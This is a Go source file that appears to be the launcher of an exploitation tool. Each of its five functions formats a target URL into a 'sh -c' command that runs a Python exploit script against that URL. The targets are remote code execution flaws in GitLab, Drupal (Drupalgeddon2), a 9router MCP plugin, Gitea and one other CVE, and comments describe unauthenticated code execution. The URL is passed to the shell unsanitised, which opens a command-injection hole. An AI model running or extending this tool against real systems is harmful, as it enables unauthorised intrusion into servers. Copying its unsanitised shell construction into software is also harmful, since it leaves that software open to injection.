package main



import (


"os/exec"
"fmt"
)









func cve_2021_22205 ( url string)  {


//using python by line cmd to trigger exploit in url


cmd := fmt.Sprintf("python3 pocs/cve_2021_22205.py  %s",  url)
 
//fmt.Println(cmd)
 
c := exec.Command("sh",  "-c" ,  cmd) 
out , err_combined := c.CombinedOutput()
if err_combined != nil { fmt.Println(err_combined);return}
  
out_str := string(out)

fmt.Println(out_str)

}



func cve_2025_55182( url string)  {


//using python by line cmd to trigger exploit in url


cmd := fmt.Sprintf("python3 pocs/cve_2025_55182.py %s",  url)
 
//fmt.Println(cmd)

c := exec.Command("sh",  "-c" ,  cmd) 
out , err_combined := c.CombinedOutput()
if err_combined != nil { fmt.Println(err_combined);return}
  
out_str := string(out)

fmt.Println(out_str)

}







func drupal( url string)  {


//using python by line cmd to trigger exploit in url (CVE-2018-7600 Drupalgeddon2)
//unauthenticated: injects '#post_render' in the register form and reads the output in-band


cmd := fmt.Sprintf("python3 pocs/cve_2018_7600.py %s",  url)

//fmt.Println(cmd)

c := exec.Command("sh" , "-c" ,  cmd)
out , err_combined := c.CombinedOutput()
if err_combined != nil { fmt.Println(err_combined);return}

out_str := string(out)

fmt.Println(out_str)

}




func router9( url string)  {


//using python by line cmd to trigger exploit in url (9router MCP custom plugin RCE)
//unauthenticated: registers a custom plugin then opens its SSE route to spawn it


cmd := fmt.Sprintf("python3 pocs/cve_9router.py %s",  url)

//fmt.Println(cmd)

c := exec.Command("sh" , "-c" ,  cmd)
out , err_combined := c.CombinedOutput()
if err_combined != nil { fmt.Println(err_combined);return}

out_str := string(out)

fmt.Println(out_str)

}




func gitea( url string)  {


//using python by line cmd to trigger exploit in url (CVE-2026-60004 diffpatch RCE)
//registers its own account, creates a repo and reads the command output in-band


cmd := fmt.Sprintf("python3 pocs/cve_2026_60004.py %s",  url)

//fmt.Println(cmd)

c := exec.Command("sh" , "-c" ,  cmd)
out , err_combined := c.CombinedOutput()
if err_combined != nil { fmt.Println(err_combined);return}

out_str := string(out)

fmt.Println(out_str)

}
